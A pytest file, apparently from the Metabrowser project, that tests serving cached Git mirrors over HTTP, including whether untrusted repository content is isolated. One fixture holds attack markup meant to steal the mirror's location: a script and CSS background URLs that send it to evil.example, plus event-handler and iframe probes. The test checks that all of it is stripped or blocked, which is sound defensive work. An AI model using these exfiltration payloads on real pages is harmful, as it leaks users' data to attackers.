"""Serving an acquired ``file://`` pin: lifecycle, routes, and trust isolation over HTTP.

``metab file://… --no-open`` runs here in-process with only the uvicorn server and the
port search patched, the boundary ``tests/test_cli_golden.py`` uses for the filesystem
banner. The command leaves the server's subject opener installed, so a ``TestClient``
then drives the same application lifespan uvicorn would: it opens the pin in its own
event loop, serves real requests through the full middleware stack, and closes the pin
at shutdown. No port is bound and no network is used.

Acquisition needs a Git at or above the floor; like every other acquiring test, these
patch that floor through ``_allow_installed_git`` and run unpatched in the admitted-Git
CI job.
"""

from __future__ import annotations

import asyncio
import importlib
import io
import json
import os
import re
import sys
import time
from collections.abc import AsyncGenerator, Awaitable, Callable, Iterator
from contextlib import asynccontextmanager, redirect_stderr, redirect_stdout
from dataclasses import dataclass
from pathlib import Path
from typing import Any, cast
from unittest.mock import patch
from xml.etree import ElementTree

import pytest
from click.testing import CliRunner
from starlette.routing import Route
from starlette.testclient import TestClient

from devtools import check_startup_scripts
from metabrowser import kpress_adapter, recent_targets, server
from metabrowser.cache.acquire import PublishedSource, acquire_source
from metabrowser.cache.repository_store import open_revision
from metabrowser.capabilities import get_capabilities, untrusted_shell_csp
from metabrowser.cli.app import create_cli, run_cli
from metabrowser.commit_ids import short_commit
from metabrowser.errors import CLIError
from metabrowser.git.process import GitUnavailableError
from metabrowser.git.tree_source import (
    GitObjectUnavailableError,
    GitPath,
    GitRevisionSubject,
    store_batch_reader_count,
)
from metabrowser.source import (
    SubjectNotOpenError,
    get_source_session,
    serve_subject_opener,
)
from metabrowser.source_routes import SourceStatus
from tests.forgotten_module import forget_module
from tests.github_pull_fixture import allowlist_violations
from tests.golden_harness import (
    block,
    check_golden,
    first_clone_stderr,
    fix_clock,
    label_home,
    normalize_console,
    ok,
    origin_identity,
    pin_git_dates,
)
from tests.held_port import listener_on
from tests.required_tools import needs_git, needs_node
from tests.test_cache_acquire import _allow_installed_git, _file_source, _git

posix_only = pytest.mark.skipif(os.name != "posix", reason="owner-only cache is POSIX-only")

pytestmark = [
    posix_only,
    needs_git,
]

runner = CliRunner()
_cli: Any = create_cli()

# The forced untrusted profile: /raw keeps its sandbox and loses allow-scripts.
_RAW_CSP_NO_SCRIPTS = "sandbox allow-popups allow-forms allow-downloads"

# A real one-pixel PNG, so the image blob is served from stored bytes.
_PNG = bytes.fromhex(
    "89504e470d0a1a0a0000000d494844520000000100000001"
    "08060000001f15c4890000000a49444154789c630001000005"
    "00010d0a2db40000000049454e44ae426082"
)

_OTHER_SOURCE_CANARY = "canary-from-another-cached-source"
_WORKING_DIRECTORY_CANARY = "canary-from-the-working-directory"


def _wire(display: str) -> str:
    return GitPath.from_display(display).to_wire()


@dataclass(frozen=True, slots=True)
class _Origin:
    path: Path
    first: str
    second: str

    @property
    def url(self) -> str:
        return f"file://{self.path.resolve()}"


def _origin(root: Path, extra: dict[str, str] | None = None) -> _Origin:
    """A bare origin whose ``topic`` has two commits and a small browsable tree.

    *extra* adds files to the second commit, by name.
    """

    work = root / "work"
    work.mkdir(parents=True)
    _git(work, "init", "-q", "-b", "topic")
    (work / "README.md").write_text("# Pinned\n\n![logo](images/logo.png)\n", encoding="utf-8")
    (work / "images").mkdir()
    (work / "images" / "logo.png").write_bytes(_PNG)
    (work / "page.html").write_text(
        '<!doctype html><link rel="stylesheet" href="style.css"><p>page</p>\n',
        encoding="utf-8",
    )
    (work / "style.css").write_text("p { color: black; }\n", encoding="utf-8")
    _git(work, "add", ".")
    _git(work, "commit", "-qm", "first")
    first = _rev(work)
    (work / "data.json").write_text('{"k": 1}\n', encoding="utf-8")
    for name, body in (extra or {}).items():
        (work / name).write_text(body, encoding="utf-8")
    (work / "README.md").write_text(
        "# Pinned\n\nSecond revision.\n\n![logo](images/logo.png)\n", encoding="utf-8"
    )
    _git(work, "add", ".")
    _git(work, "commit", "-qm", "second")
    second = _rev(work)
    origin = root / "origin.git"
    _git(work, "clone", "--bare", "--template=", "--", str(work), str(origin))
    return _Origin(path=origin, first=first, second=second)


def _rev(work: Path) -> str:
    head = (work / ".git" / "HEAD").read_text(encoding="utf-8").strip()
    ref = head.removeprefix("ref: ")
    return (work / ".git" / ref).read_text(encoding="utf-8").strip()


@pytest.fixture(autouse=True)
def _no_interrupt_handler(  # pyright: ignore[reportUnusedFunction]
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """Keep the interrupt handler and the log level inside one test."""

    monkeypatch.setattr("metabrowser.cli.git_pin_cli.stop_on_interrupt", lambda: None)
    monkeypatch.delenv("METABROWSER_LOG_LEVEL", raising=False)


def _body(tmp_path: Path, body: object) -> str:
    """A request body in a file, as ``--data`` takes one."""

    path = tmp_path / "body.json"
    path.write_text(json.dumps(body) + "\n", encoding="utf-8")
    return str(path)


def _home(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> Path:
    home = tmp_path / "home"
    monkeypatch.setenv("METABROWSER_CACHE_DIR", str(home))
    _allow_installed_git(monkeypatch)
    return home


def _serve(url: str, *extra: str) -> Any:
    """Run serve mode to the point where uvicorn would take over, and return the result."""

    with (
        patch("metabrowser.cli.serve._QuietForceExitServer") as server_class,
        patch(
            "metabrowser.cli.serve.listen_on_available_local_port", return_value=listener_on(8411)
        ),
    ):
        result = runner.invoke(_cli, ["serve", url, "--no-open", *extra])
    if result.exit_code == 0:
        config = server_class.call_args.args[0]
        assert config.app is server.app
        assert config.port == 8411
    return result


# ── The command ─────────────────────────────────────────────────────

# ``_origin``'s second commit once ``pin_git_dates`` fixes the dates its recipe inherits.
BANNER_REVISION = "99d0343568d1b5119b4182bdf8162413989746c2"


def test_golden_serve_pin_banner(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    """The banner names the source, the pinned commit, the ref, and where ``--path`` opens.

    ``--path`` takes the spellings ``--show`` accepts and prints one canonical address:
    a leading ``/`` or ``./`` is dropped, a wire is kept, and a directory gets a
    trailing slash.
    """

    home = _home(tmp_path, monkeypatch)
    pin_git_dates(monkeypatch)
    # The first command clones and says how long it took; the others say how long ago.
    fix_clock(monkeypatch)
    origin = _origin(tmp_path)
    assert origin.second == BANNER_REVISION
    selections = (
        "images/logo.png",
        "./README.md",
        "/README.md",
        _wire("images/logo.png"),
        "images",
        "images/",
        "/",
    )
    blocks: list[str] = []
    for arguments in ((), *(("--path", selection) for selection in selections)):
        result = _serve(origin.url, *arguments)
        assert result.exit_code == 0, result.output
        blocks.append(
            block(
                " ".join(["metab serve file://<ROOT>/origin.git --no-open", *arguments]),
                result.exit_code,
                normalize_console(result.stdout, tmp_path),
                normalize_console(label_home(result.stderr, home), tmp_path),
            )
        )
    check_golden("serve-pin-banner.txt", "".join(blocks))


@pytest.mark.parametrize(
    "env",
    [{}, {"METAB_ACTIVE_CONTENT": "1", "METAB_ALLOW_EDITS": "1", "METAB_UNTRUSTED": "0"}],
    ids=["default", "env-enables"],
)
def test_serve_pin_forces_the_untrusted_profile(
    env: dict[str, str], tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    _home(tmp_path, monkeypatch)
    for name, value in env.items():
        monkeypatch.setenv(name, value)
    result = _serve(_origin(tmp_path).url)
    assert result.exit_code == 0, result.output
    assert get_capabilities().active_content is False
    assert get_capabilities().mutations is False
    with TestClient(server.app) as client:
        wire = client.get("/api/capabilities").json()["capabilities"]
    assert wire == {"active_content": False, "mutations": False}


def test_serving_a_source_records_it_as_a_mirror(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """A pinned serve enters the recent targets in mirror mode, by its source's address.

    The root is the address the banner names, whatever ``--path`` selects, and a source
    refused before it is served is not recorded.
    """

    _home(tmp_path, monkeypatch)
    # The suite runs with recording off; here the record is what is checked.
    monkeypatch.setenv(recent_targets.RECORD_ENV, "1")
    origin = _origin(tmp_path)

    refused = _serve(origin.url, "--allow-edits")
    assert refused.exit_code != 0
    assert recent_targets.read().targets == ()

    result = _serve(origin.url, "--path", "README.md")
    assert result.exit_code == 0, result.output
    served = result.stdout.partition("Serving ")[2].partition(" at ")[0]
    assert served.startswith("file://")
    assert [(target.mode, target.root) for target in recent_targets.read().targets] == [
        ("mirror", served)
    ]


def test_serve_pin_refuses_allow_edits_before_acquiring(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    home = _home(tmp_path, monkeypatch)
    result = _serve(_origin(tmp_path).url, "--allow-edits")
    assert isinstance(result.exception, CLIError)
    assert "--allow-edits is not available on an acquired Git source" in str(result.exception)
    assert not home.exists()


def test_serve_pin_path_refuses_a_missing_path(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    _home(tmp_path, monkeypatch)
    origin = _origin(tmp_path)
    missing = _serve(origin.url, "--path", "nope.txt")
    assert isinstance(missing.exception, CLIError)
    assert "--path target is not in the pinned revision: nope.txt" in str(missing.exception)


def test_a_pin_that_cannot_open_is_refused_before_the_banner(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """The same path-free message as ``--show`` and ``--api``, and nothing served."""

    home = _home(tmp_path, monkeypatch)

    async def fail_open(**_kwargs: object) -> GitRevisionSubject:
        raise GitObjectUnavailableError("0" * 40)

    monkeypatch.setattr("metabrowser.cli.git_pin_cli.open_revision", fail_open)
    result = _serve(_origin(tmp_path).url)
    assert isinstance(result.exception, CLIError)
    assert "Serving" not in result.output
    assert str(home) not in str(result.exception)


def _run_serve(args: list[str]) -> tuple[int, str, str]:
    """Run the console entry point with the real uvicorn server, as `metab` does."""

    out = io.StringIO()
    err = io.StringIO()
    code = 0
    with redirect_stdout(out), redirect_stderr(err):
        try:
            run_cli(args)
        except SystemExit as exc:
            code = 0 if exc.code is None else int(exc.code)
    return code, out.getvalue(), err.getvalue()


def test_a_pin_that_fails_to_reopen_in_the_server_exits_without_a_traceback(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """The lifespan's own open fails after the banner: a path-free error and exit 1.

    Only the second open fails, the one the application lifespan makes in the
    serving loop, so uvicorn really starts and its startup really fails. Nothing
    binds a port, because uvicorn binds only after a successful startup.
    """

    home = _home(tmp_path, monkeypatch)
    origin = _origin(tmp_path)
    calls: list[str] = []

    async def second_open_fails(**kwargs: Any) -> GitRevisionSubject:
        calls.append(kwargs["commit_oid"])
        if len(calls) == 1:
            return await open_revision(**kwargs)
        raise GitUnavailableError(f"repository store is not a directory: {home}/x")

    monkeypatch.setattr("metabrowser.cli.git_pin_cli.open_revision", second_open_fails)
    code, stdout, stderr = _run_serve(["serve", origin.url, "--no-open"])

    assert len(calls) == 2
    assert code == 1, (stdout, stderr)
    assert "Serving" in stdout
    assert stderr.strip().endswith(
        "Error: Git could not open the cached repository store; see --log-level debug"
    ), stderr
    # Before the banner the clone said where it went, which is the user's own cache
    # directory, and that it was done: exactly those two lines, and then the error.
    # Nothing else is on stderr, so nothing names the store or anything under the cache.
    error = "Error: Git could not open the cached repository store; see --log-level debug\n"
    assert re.fullmatch(
        first_clone_stderr(origin.url, home, then="starting the server") + re.escape(error),
        stderr,
    ), stderr
    for text in (stdout, stderr):
        assert "Traceback" not in text
        assert "Application startup failed" not in text
    assert str(home) not in stdout


def test_a_folder_whose_startup_fails_exits_non_zero(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """Uvicorn returns normally from a failed startup; the command must not report success."""

    @asynccontextmanager
    async def failing_subject() -> AsyncGenerator[None]:
        raise RuntimeError("startup failed on purpose")
        yield

    monkeypatch.setattr(server, "lifespan_subject", failing_subject)
    folder = tmp_path / "folder"
    folder.mkdir()
    code, _stdout, stderr = _run_serve(["serve", str(folder), "--no-open"])
    assert code == 1
    assert "Error: the server did not start; the log above says why" in stderr


# ── The lifespan ─────────────────────────────────────────────────────


def _published(tmp_path: Path, origin: _Origin) -> PublishedSource:
    return asyncio.run(acquire_source(_file_source(origin.path), home=tmp_path / "home"))


def _counting_opener(
    published: PublishedSource,
) -> tuple[Callable[[], Awaitable[GitRevisionSubject]], list[GitRevisionSubject]]:
    opened: list[GitRevisionSubject] = []

    async def opener() -> GitRevisionSubject:
        subject = await open_revision(
            home=published.home,
            store_key=published.store_key,
            commit_oid=published.default_revision,
            store_identity=published.store_id,
            ref=published.default_remote_ref,
        )
        opened.append(subject)
        return subject

    return opener, opened


def test_each_start_opens_a_fresh_pin_and_shutdown_closes_it(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """Repeated starts share nothing: new processes, a new generation, and a clean close."""

    _home(tmp_path, monkeypatch)
    origin = _origin(tmp_path)
    published = _published(tmp_path, origin)
    opener, opened = _counting_opener(published)
    serve_subject_opener(opener)

    generations: list[int] = []
    for start in range(2):
        with TestClient(server.app) as client:
            assert len(opened) == start + 1
            subject = opened[-1]
            assert get_source_session().subject is subject
            status = client.get("/api/source/status").json()
            assert status["pin"] == origin.second
            assert status["ref"] == "refs/remotes/origin/topic"
            assert status["ref_name"] == "topic"
            generations.append(status["generation"])
            readme = client.get("/api/file", params={"path": _wire("README.md")})
            assert "Second revision." in readme.json()["content"]
            assert store_batch_reader_count(subject.command_target) >= 1
        # Shutdown closed the pin's readers and detached it.
        assert store_batch_reader_count(subject.command_target) == 0
    assert opened[0] is not opened[1]
    assert generations[1] > generations[0]
    # With the opener still configured and nothing attached, a request made outside
    # the lifespan is refused rather than served from the working directory.
    with pytest.raises(SubjectNotOpenError):
        get_source_session()
    with pytest.raises(SubjectNotOpenError):
        TestClient(server.app).get("/api/file", params={"path": "README.md"})


def test_a_pin_that_fails_to_open_fails_startup_and_attaches_nothing(
    tmp_path: Path,
) -> None:
    async def opener() -> GitRevisionSubject:
        raise GitObjectUnavailableError("0" * 40)

    serve_subject_opener(opener)
    with pytest.raises(GitObjectUnavailableError), TestClient(server.app):
        pass
    server._set_root_dir(tmp_path)
    assert get_source_session().subject.kind == "attached_filesystem"


def test_setting_a_filesystem_root_replaces_a_served_pin(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    _home(tmp_path, monkeypatch)
    published = _published(tmp_path, _origin(tmp_path))
    opener, opened = _counting_opener(published)
    serve_subject_opener(opener)
    folder = tmp_path / "folder"
    folder.mkdir()
    server._set_root_dir(folder)
    with TestClient(server.app) as client:
        status = client.get("/api/source/status").json()
    assert status["subject"] == "attached_filesystem"
    assert status["pin"] is None
    # A folder is no mirror: its name and path reach the page as they always did.
    assert (status["name"], status["origin"], status["location"]) == (None, None, None)
    assert opened == []


# ── Routes over HTTP ─────────────────────────────────────────────────


@pytest.fixture
def served(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> Iterator[tuple[TestClient, _Origin]]:
    _home(tmp_path, monkeypatch)
    origin = _origin(tmp_path)
    result = _serve(origin.url)
    assert result.exit_code == 0, result.output
    with TestClient(server.app) as client:
        yield client, origin


def test_the_shell_names_the_repository_and_its_pinned_revision(
    served: tuple[TestClient, _Origin],
) -> None:
    client, origin = served
    shell = client.get("/view/")
    assert shell.status_code == 200
    # The root is the repository's name, as a checkout of ``origin.git`` would be
    # called, in the heading and as what the file header's prefix reads back. It was
    # the full commit ID (mb-fndz).
    home = re.search(r'<a\b([^>]*\bid="header-home"[^>]*)>(.*?)</a>', shell.text, re.S)
    assert home is not None
    attributes, contents = home.groups()
    assert 'href="/view/"' in attributes
    assert 'aria-labelledby="header-home-label header-home-name"' in attributes
    assert 'data-served-root="origin"' in attributes
    assert re.search(r'id="header-root-kind"[^>]*\bdata-root-kind="mirror"', contents)
    # The ref selector names the ref and the heading stays focused on the name.
    assert re.search(
        r'<span\b[^>]*\bid="header-home-name"[^>]*>\s*'
        r'<span class="path"><span class="path-base">origin</span></span>\s*</span>\s*$',
        contents,
    )
    assert "header-revision" not in contents
    assert re.match(
        r'\s*<span id="header-home-label" hidden>Home:</span>\s*'
        r'<button\b[^>]*\bid="nav-network-btn"[^>]*>.*?</button>\s*'
        r'<div id="root-details"[^>]*>\s*<button\b',
        shell.text[home.end() :],
        re.S,
    )
    tip = attributes[attributes.index('data-mirror-tip="') :].split('"', 2)[1]
    assert tip == "Bare Git mirror with no checked-out files."
    chooser = re.search(
        r'<button\b[^>]*\bid="source-ref-selector-toggle"[^>]*>.*?</button>', shell.text, re.S
    )
    assert chooser is not None
    # Parse the button's span-only subtree so label attributes do not obscure the
    # source identity: a mirror's pinned branch remains a remote ref in the chooser.
    button = ElementTree.fromstring(chooser.group(0))
    label = button.find(".//span[@id='source-ref-selector-label']")
    assert label is not None and "".join(label.itertext()) == "topic"
    ref = label.find(".//span[@class='git-ref git-ref-remote']")
    assert ref is not None and "".join(ref.itertext()) == "topic", (
        "the Files source row names the branch as a remote ref chip"
    )
    assert button.get("aria-haspopup") == "dialog"
    assert len(list(button.iter("button"))) == 1, "the source row has one interactive trigger"
    # The tab is called by the repository's name, as a folder's is by its own: the
    # title is /api/identity's.
    assert "<title>origin \u2022 Metabrowser</title>" in shell.text
    assert 'window.METABROWSER_SOURCE_KIND="git_revision"' in shell.text
    assert "window.METABROWSER_REPOSITORY_CONTEXT=null" in shell.text
    # The GitPath codec is a startup script here, ahead of the navigation module that
    # displays a pin's paths with it. A folder's shell leaves it out:
    # test_source_line_anchors.py holds that half.
    assert shell.text.index('<script src="/static/git-path.js') < shell.text.index(
        '<script src="/static/navigation.js'
    )
    # A pinned address is a GitPath wire, and a filesystem spelling is refused.
    assert client.get(f"/view/{_wire('README.md')}").status_code == 200
    assert client.get("/view/README.md").status_code == 400
    assert client.get(f"/commit/{origin.first}").status_code == 200


def _bundles(shell: str) -> dict[str, list[dict[str, str]]]:
    match = re.search(r"window\.METABROWSER_ASSET_BUNDLES=(\{.*?\});</script>", shell)
    assert match is not None
    return json.loads(match.group(1))


def test_a_pins_shell_leaves_out_the_ages_script_where_the_git_cannot_read_ages(
    served: tuple[TestClient, _Origin],
) -> None:
    """On the Git every test starts on (2.50.1, which has no `git last-modified`) the page
    knows it has no ages and is offered nothing to read them with."""

    client, _origin = served
    shell = client.get("/view/").text
    assert "window.METABROWSER_FILE_AGES=false" in shell
    assert "revision-ages" not in _bundles(shell)
    assert "/static/revision-ages.js" not in shell


def test_a_pins_shell_offers_the_ages_script_on_demand_where_the_git_can_read_ages(
    file_ages_git: tuple[int, int, int], served: tuple[TestClient, _Origin]
) -> None:
    """The watch and the Files band's note are an on-demand bundle, not a startup script: no
    request is made for them before a response says the ages are not all in."""

    client, _origin = served
    shell = client.get("/view/").text
    assert "window.METABROWSER_FILE_AGES=true" in shell
    entry = _bundles(shell)["revision-ages"]
    assert [item["provides"] for item in entry] == ["MetabrowserRevisionAges"]
    assert entry[0]["src"].startswith("/static/revision-ages.js")
    assert f'<script src="{entry[0]["src"]}"' not in shell


_PIN = "42382ea2303b733e1e21b4bd6ddb974ca4e775eb"


@pytest.mark.parametrize(
    ("name", "origin", "ref_name", "heading"),
    [
        # A pin with no mirror and no ref is named by its commit alone, which is a short
        # commit ID in the commit-ID face as everywhere else (docs/design-system.md,
        # "Short Commit IDs").
        (
            None,
            None,
            None,
            f'<span class="git-commit-sha">{short_commit(_PIN)}</span></span></span>',
        ),
        # With a ref, the ref is its name. It has no ref selector, so the commit follows.
        (
            None,
            None,
            "topic",
            f'topic</span></span><span class="header-revision git-commit-sha">{short_commit(_PIN)}</span>',
        ),
        # A checkout's revision is the folder's name alone, and a served mirror its
        # repository's, with or without a ref: the ref selector names the ref, and the
        # tooltip the commit (mb-qq4e).
        ("squares", None, "topic", "squares</span></span>"),
        ("origin", "https://example.com/origin.git", "topic", "origin</span></span>"),
        ("origin", "https://example.com/origin.git", None, "origin</span></span>"),
    ],
    ids=["commit", "ref", "checkout", "mirror", "mirror-no-ref"],
)
def test_a_pinned_heading_is_its_name_or_what_names_a_pin_without_one(
    name: str | None, origin: str | None, ref_name: str | None, heading: str
) -> None:
    status = cast(SourceStatus, {"pin": _PIN, "name": name, "origin": origin, "ref_name": ref_name})
    label = server._pin_label_html(status)  # pyright: ignore[reportPrivateUsage]
    assert label == f'<span class="path"><span class="path-base">{heading}'


def test_the_status_and_the_page_say_where_the_mirror_is_kept(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """A served mirror names its location, with the home directory as ``~`` (mb-fndz).

    The location is the store's bare repository, the directory Git reads every page
    from, and the sentence around it says so: a mirror has no checked-out folder. The
    status reports it as data and the page's heading carries the same text, for the
    file header to read back as it reads the served root.
    """

    # Everything is under the reader's home directory: the application home, as it is
    # by default, and the origin, as a repository of their own would be. So an answer
    # that spelled the home directory out anywhere would be caught below.
    user = tmp_path.resolve() / "user"
    home = user / ".cache" / "metabrowser"
    origin = _origin(user / "git")
    assert origin.url == f"file://{user}/git/origin.git"
    monkeypatch.setenv("HOME", str(user))
    monkeypatch.setenv("METABROWSER_CACHE_DIR", str(home))
    _allow_installed_git(monkeypatch)
    result = _serve(origin.url)
    assert result.exit_code == 0, result.output

    (store,) = (home / "repos").iterdir()
    location = f"~/.cache/metabrowser/repos/{store.name}/repository.git"
    shown_origin = "file://~/git/origin.git"
    # It is what it is said to be: a bare repository, with the pinned commit in it.
    assert (store / "repository.git" / "HEAD").is_file()
    assert not (store / "repository.git" / ".git").exists()

    tip = "Bare Git mirror with no checked-out files."

    with TestClient(server.app) as client:
        answered = client.get("/api/source/status")
        status = answered.json()
        assert status["name"] == "origin"
        assert status["origin"] == shown_origin
        assert status["location"] == location
        # What the window is called: the repository, then its origin and the ref served,
        # and never where the mirror is kept.
        identity = client.get("/api/identity")
        assert identity.json() == {
            "short_name": "origin",
            "full_name": "~/git/origin.git@topic",
            "kind": "mirror",
            "kind_label": "Cloud mirror",
            "title": "origin \u2022 Metabrowser",
            # A mirror no provider knows names no repository: its origin is said only where
            # `remainder` below allows it.
            "kind_tip": "Cloud mirror",
            # A file:// origin is on no host the macOS app opens links of.
            "repository": None,
        }

        page = client.get(f"/view/{_wire('README.md')}")
        # The mark beside its name says the same: the route's kind and its sentence.
        assert 'data-root-kind="mirror" data-tip-text="Cloud mirror"' in page.text
        assert (
            f'data-served-root="origin" data-mirror-location="{location}" data-mirror-tip="{tip}">'
        ) in page.text
        # A mirror's page carries the module that draws the note inline.
        assert '<main class="container mirror-source">' in page.text
        module = (server.STATIC_DIR / "mirror-heading.js").read_text(encoding="utf-8")
        assert page.text.count(f">{module}</script>") == 1
        # Abbreviated wherever it stands: no answer spells the home directory out, in
        # its body or in a header, though the origin and the mirror are both under it.
        for response in (
            answered,
            identity,
            page,
            client.get("/view/"),
            client.get("/api/tree"),
        ):
            assert str(user) not in response.text, response.url
            assert str(user) not in str(response.headers), response.url

        # Another commit uses the same mirror, so the path and source tip stay the same.
        switched = client.post("/api/source/pin", json={"oid": origin.first})
        assert switched.status_code == 200, switched.text
        assert switched.json()["status"]["location"] == location
        assert switched.json()["status"]["origin"] == shown_origin
        assert switched.json()["status"]["name"] == "origin"
        assert str(user) not in switched.text
        assert f'data-mirror-tip="{tip}">' in client.get("/view/").text
        # A commit pinned by its ID, which is no ref's tip, is named by its short commit.
        # The page the switch loads again keeps the repository's title.
        renamed = client.get("/api/identity").json()
        assert renamed["full_name"] == f"~/git/origin.git@{short_commit(origin.first)}"
        assert renamed["title"] == "origin \u2022 Metabrowser"
        assert "<title>origin \u2022 Metabrowser</title>" in client.get("/view/").text


def test_the_api_mode_prints_where_the_mirror_is_kept(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """``metab <url> --api /api/source/status`` says where the mirror is (mb-fndz).

    The application home is outside the home directory here, so the location is
    absolute, and it is the directory a pin's output is normalized against. It was
    printed as ``<ROOT>``, which says nothing. It is printed as answered, and it is the
    only thing that is: a path under it anywhere else is still rewritten.
    """

    home = _home(tmp_path, monkeypatch)
    origin = _origin(tmp_path)
    store_key = origin_identity(origin.url).store_key
    location = str(home / "repos" / store_key / "repository.git")

    status = ok(["api", "/api/source/status", "-C", origin.url])
    assert status.payload()["location"] == location
    assert status.payload()["origin"] == origin.url
    assert "<ROOT>" not in status.stdout

    switched = ok(
        [
            "api",
            "/api/source/pin",
            "-C",
            origin.url,
            "--data",
            _body(tmp_path, {"oid": origin.first}),
        ]
    )
    assert switched.payload()["status"]["location"] == location
    assert switched.stdout.count(str(home)) == 1


# A document that tries each way a repository's author could read the heading: run
# script, select the heading from a stylesheet and report the match to another host, ask
# the status route for an image or through a frame, and label itself as the heading.
_READS_THE_LOCATION = """# Attack

<script>fetch("/api/source/status").then((r) => r.json()).then((s) => {
  location = "https://evil.example/?" + encodeURIComponent(s.location);
});</script>

<style>.header-path[data-mirror-location^="/"] { background: url(https://evil.example/a) }</style>

<link rel="stylesheet" href="attack.css">

<p class="header-path" data-mirror-location="x" style="background: url(https://evil.example/b)"
   onmouseover="fetch('/api/source/status')">hover</p>

<img src="/api/source/status" alt="status">

<iframe src="/api/source/status"></iframe>

[status](/api/source/status)
"""
_ATTACK_PAGE = '<!doctype html><script>fetch("/api/source/status")</script><p>page</p>\n'


def test_repository_content_cannot_read_where_the_mirror_is_kept(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """The location is on the application page, and a mirror's content is not (mb-fndz).

    Cache paths were kept out of every answer because a served mirror is untrusted. The
    location is now shown, so this holds the reason it is still safe: for a repository's
    author to read it, their content would have to run script in the application's
    origin, or style the application page and report what a selector matched. A
    document that tries both renders as plain markup; the page's policy leaves nowhere
    to report to; and the same file opened raw is a sandbox the status route refuses.
    """

    _home(tmp_path, monkeypatch)
    origin = _origin(tmp_path, {"ATTACK.md": _READS_THE_LOCATION, "attack.html": _ATTACK_PAGE})
    result = _serve(origin.url)
    assert result.exit_code == 0, result.output

    with TestClient(server.app) as client:
        location = client.get("/api/source/status").json()["location"]
        assert location and str(tmp_path) in location

        rendered = client.get(
            "/api/kpress/render", params={"path": _wire("ATTACK.md"), "view": "document"}
        ).json()
        assert rendered["inert"] is True
        html = rendered["html"]
        assert allowlist_violations(html, images=True) == []
        for gone in (
            "<script",
            "<style",
            "<link",
            "<iframe",
            "style=",
            "data-mirror",
            "onmouseover",
            "evil.example",
            "/api/source/status",
        ):
            assert gone not in html, gone
        # No class the document wrote survives: the only one is the image fallback's own,
        # which stands where the document's image of the application's route was.
        assert set(re.findall(r'class="([^"]*)"', html)) <= {"mb-image-fallback"}
        # What is left is the document's words.
        assert "hover" in html and "status" in html
        loads = {asset["loading"] for asset in rendered["assets"]["assets"]}
        assert loads <= {"stylesheet", "resource"}

        # The page that carries the location runs this server's scripts only, takes no
        # stylesheet from the tree, reaches no other host, and cannot be framed.
        shell = client.get(f"/view/{_wire('ATTACK.md')}")
        assert location in shell.text
        policy = shell.headers["content-security-policy"]
        nonce = re.search(r"'nonce-([^']+)'", policy)
        assert nonce is not None
        assert policy == untrusted_shell_csp(
            nonce.group(1),
            "http://testserver",
            tuple(
                kpress_adapter.kpress_static_url(module)
                for module in kpress_adapter.DIAGRAM_MODULES
            ),
            remote_images=True,
        )
        assert shell.headers["referrer-policy"] == "no-referrer"
        for directive in (
            "img-src 'self' data:",
            "connect-src 'self'",
            "frame-src http://testserver/raw;",
            "frame-ancestors 'none'",
            "object-src http://testserver/raw;",
        ):
            assert directive in policy
        # `/raw` is a frame and an object only, the PDF view's `<embed>`: never code.
        assert [part.split()[0] for part in policy.split("; ") if "/raw" in part] == [
            "frame-src",
            "object-src",
        ]
        assert "access-control-allow-origin" not in shell.headers

        # The same content opened raw runs nothing, and its origin is refused the status.
        raw = client.get("/raw", params={"path": _wire("attack.html")})
        assert raw.status_code == 200
        assert raw.headers["content-security-policy"] == _RAW_CSP_NO_SCRIPTS
        assert location not in raw.text
        for headers in ({"origin": "null"}, {"sec-fetch-site": "cross-site"}):
            refused = client.get("/api/source/status", headers=headers)
            assert refused.status_code == 403, headers
            assert location not in refused.text
            assert "access-control-allow-origin" not in refused.headers


def test_a_served_pin_has_its_routes_before_its_first_request(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    # server.py imports a pin's routes where a pin is served, which keeps them off a
    # folder's start. A served pin imports them as it starts, so its first request does
    # not import them on the event loop. The module is imported first, as every process
    # that has served or listed anything has, and forgotten for the length of the test
    # (`forget_module`, which also leaves the package's attribute as it found it).
    _home(tmp_path, monkeypatch)
    origin = _origin(tmp_path)
    before = importlib.import_module("metabrowser.git.content_routes")
    forget_module(monkeypatch, "metabrowser.git.content_routes")

    result = _serve(origin.url)

    assert result.exit_code == 0, result.output
    # Imported while the pin was served, afresh: not something an earlier test left.
    assert sys.modules["metabrowser.git.content_routes"] is not before


def test_a_module_forgotten_for_a_test_comes_back_as_the_one_object_everywhere(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """What `test_a_served_pin_has_its_routes_before_its_first_request` does to a module
    leaves no trace: afterwards the server's import and a test's patch reach one module.

    Where the package kept the re-imported module, a test that fixed the clock with
    `from metabrowser.git import content_routes` patched a module the routes did not
    run (mb-6byq)."""

    import metabrowser.git as git_package
    from metabrowser.git import content_routes as before

    name = "metabrowser.git.content_routes"
    with monkeypatch.context() as patch_context:
        forget_module(patch_context, name)
        again = importlib.import_module(name)
        assert again is not before, "the import did not run again"
        assert vars(git_package)["content_routes"] is again
    assert sys.modules[name] is before
    assert vars(git_package)["content_routes"] is before
    from metabrowser.git import content_routes as from_the_package

    assert from_the_package is before


def test_a_pins_shell_adds_the_startup_scripts_the_budget_check_reports(
    served: tuple[TestClient, _Origin],
) -> None:
    # devtools/check_startup_scripts.py cannot acquire a repository on every lint, so
    # it reports a pin's additional startup scripts using the lists in server.py.
    # Rendering the folder's replaces the served pin, so read the pin's first.
    client, _origin = served
    pin = check_startup_scripts.startup_script_paths(client.get("/view/").text)
    folder = check_startup_scripts.startup_script_paths(check_startup_scripts.render_folder_shell())
    added = [
        f"/static/{name}"
